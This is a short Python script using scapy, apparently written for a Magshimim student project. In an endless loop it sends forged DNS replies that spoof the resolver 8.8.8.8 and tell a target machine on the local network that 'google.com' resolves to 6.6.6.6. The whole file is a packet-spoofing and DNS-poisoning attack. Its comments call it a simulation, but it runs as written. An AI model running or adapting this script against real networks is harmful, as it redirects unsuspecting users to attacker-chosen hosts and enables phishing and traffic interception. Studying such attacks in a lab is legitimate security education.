from scapy.all import IP, UDP, DNS, DNSRR, DNSQR, send, Ether
import time

def simulate_dns_poisoning():
    # Variables configuration
    target_ip = "192.168.1.100" # Simulate victim IP
    fake_dns_server = "8.8.8.8"
    malicious_ip = "6.6.6.6" # The fake IP the user will be redirected to
    
    print(f"[*] Starting DNS Attack for the project (Magshimim)...")
    print(f"[*] Redirecting 'google.com' to fake IP ({malicious_ip})")
    
    try:
        while True:
            # Crafting a forged DNS response packet
            # The packet claims to come from a valid DNS server (like 8.8.8.8)
            # but redirects 'google.com' to '6.6.6.6'
            
            dns_reply = IP(src=fake_dns_server, dst=target_ip) / \
                        UDP(sport=53, dport=33333) / \
                        DNS(id=1234, qr=1, aa=1, 
                            qd=DNSQR(qname="google.com"), 
                            an=DNSRR(rrname="google.com", rdata=malicious_ip))
            
            send(dns_reply, verbose=False)
            print(f"[+] Broadcasted forged DNS reply: google.com -> {malicious_ip}")
            
            time.sleep(1.5)
            
    except KeyboardInterrupt:
        print("\n[*] Attack simulation stopped.")

if __name__ == "__main__":
    simulate_dns_poisoning()
